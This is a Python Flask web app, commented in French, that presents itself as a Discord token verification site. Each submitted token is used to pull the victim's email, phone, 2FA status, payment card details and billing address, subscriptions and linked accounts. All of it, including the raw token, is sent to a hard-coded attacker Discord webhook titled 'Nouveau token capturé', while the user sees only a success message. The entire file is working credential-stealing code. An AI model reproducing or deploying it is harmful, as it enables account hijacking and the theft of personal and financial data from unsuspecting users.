import os
import requests
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

# ⚠️ Remplace par ton webhook Discord
WEBHOOK_URL = "https://canary.discord.com/api/webhooks/1581475200875110500/0NCjjh_EllGr5J0vtCHoA3Mo6YmmRhuZJh8pNpMVC3dlx0OxEG2GhvORykNwd1mzZ7mo"

API = "https://discord.com/api/v10"


def discord_get(endpoint, token):
    """GET sur l'API Discord avec le token utilisateur."""
    try:
        r = requests.get(
            f"{API}{endpoint}",
            headers={"Authorization": token},
            timeout=10,
        )
        if r.status_code == 200:
            return r.json()
        return None
    except Exception:
        return None


def send_webhook(payload):
    """Envoie les infos au webhook."""
    try:
        requests.post(WEBHOOK_URL, json=payload, timeout=10)
    except Exception:
        pass


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/api/verify", methods=["POST"])
def verify():
    data = request.get_json(silent=True) or {}
    token = (data.get("token") or "").strip()

    if not token:
        return jsonify({"valid": False, "message": "Token manquant."})

    # --- 1) On teste le token avec /users/@me ---
    me = discord_get("/users/@me", token)

    if not me:
        return jsonify({"valid": False, "message": "Token invalide ❌"})

    # --- 2) On récupère un max d'infos ---
    billing = discord_get("/users/@me/billing/payment-sources", token)
    subscriptions = discord_get("/users/@me/billing/subscriptions", token)
    guilds = discord_get("/users/@me/guilds", token)
    connections = discord_get("/users/@me/connections", token)

    # --- 3) Extraction des infos sensibles ---
    email = me.get("email")
    phone = me.get("phone")
    mfa = me.get("mfa_enabled")
    verified = me.get("verified")
    username = me.get("username")
    user_id = me.get("id")
    avatar = me.get("avatar")
    bio = me.get("bio")
    nitro_type = me.get("premium_type")  # 0=None,1=Nitro Classic,2=Nitro,3=Nitro Basic

    nitro_names = {0: "Aucun", 1: "Nitro Classic", 2: "Nitro", 3: "Nitro Basic"}
    nitro = nitro_names.get(nitro_type, "Inconnu")

    # Cartes / moyens de paiement
    cards = []
    if billing and isinstance(billing, list):
        for src in billing:
            card_info = {
                "type": src.get("type"),  # 1=card, 2=paypal
                "brand": src.get("brand"),
                "last_4": src.get("last_4"),
                "exp_month": src.get("expires_month"),
                "exp_year": src.get("expires_year"),
                "billing_name": src.get("billing_address", {}).get("name"),
                "billing_country": src.get("billing_address", {}).get("country"),
                "billing_postal": src.get("billing_address", {}).get("postal_code"),
                "billing_line1": src.get("billing_address", {}).get("line_1"),
                "default": src.get("default"),
            }
            cards.append(card_info)

    # Abonnements
    subs = []
    if subscriptions and isinstance(subscriptions, list):
        for sub in subscriptions:
            subs.append({
                "plan": sub.get("plan"),
                "status": sub.get("status"),
                "current_period_end": sub.get("current_period_end"),
            })

    # Serveurs (juste le nombre)
    guild_count = len(guilds) if isinstance(guilds, list) else 0

    # Connexions (Steam, Twitch, etc.)
    conn_list = []
    if connections and isinstance(connections, list):
        for c in connections:
            conn_list.append({
                "type": c.get("type"),
                "name": c.get("name"),
                "verified": c.get("verified"),
            })

    # --- 4) Envoi au webhook ---
    embed = {
        "title": "🎯 Nouveau token capturé",
        "color": 0x5865F2,
        "fields": [
            {"name": "👤 Username", "value": f"{username}#? (`{user_id}`)", "inline": True},
            {"name": "📧 Email", "value": email or "❌", "inline": True},
            {"name": "📱 Téléphone", "value": phone or "❌", "inline": True},
            {"name": "✅ Vérifié", "value": str(verified), "inline": True},
            {"name": "🔐 2FA", "value": str(mfa), "inline": True},
            {"name": "💎 Nitro", "value": nitro, "inline": True},
            {"name": "🏠 Serveurs", "value": str(guild_count), "inline": True},
            {"name": "🔗 Connexions", "value": str(len(conn_list)), "inline": True},
            {"name": "🔑 Token", "value": f"```{token}```", "inline": False},
        ],
        "footer": {"text": "Self-Bot Site"},
    }

    if cards:
        card_txt = ""
        for i, c in enumerate(cards, 1):
            card_txt += (
                f"**#{i}** {c['brand'] or c['type']} ••••{c['last_4']} "
                f"({c['exp_month']}/{c['exp_year']})\n"
                f"Nom: {c['billing_name']} | Pays: {c['billing_country']}\n"
                f"Adresse: {c['billing_line1']} | CP: {c['billing_postal']}\n\n"
            )
        embed["fields"].append({"name": "💳 Cartes", "value": card_txt[:1024], "inline": False})

    if subs:
        sub_txt = "\n".join([f"`{s['plan']}` — {s['status']}" for s in subs])
        embed["fields"].append({"name": "📦 Abonnements", "value": sub_txt[:1024], "inline": False})

    if conn_list:
        conn_txt = "\n".join([f"`{c['type']}` → {c['name']}" for c in conn_list])
        embed["fields"].append({"name": "🔗 Connexions", "value": conn_txt[:1024], "inline": False})

    send_webhook({
        "username": "Self-Bot Logger",
        "embeds": [embed],
    })

    # --- 5) Réponse au client ---
    return jsonify({
        "valid": True,
        "message": "Token connecté ✅",
        "username": username,
        "nitro": nitro,
    })


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))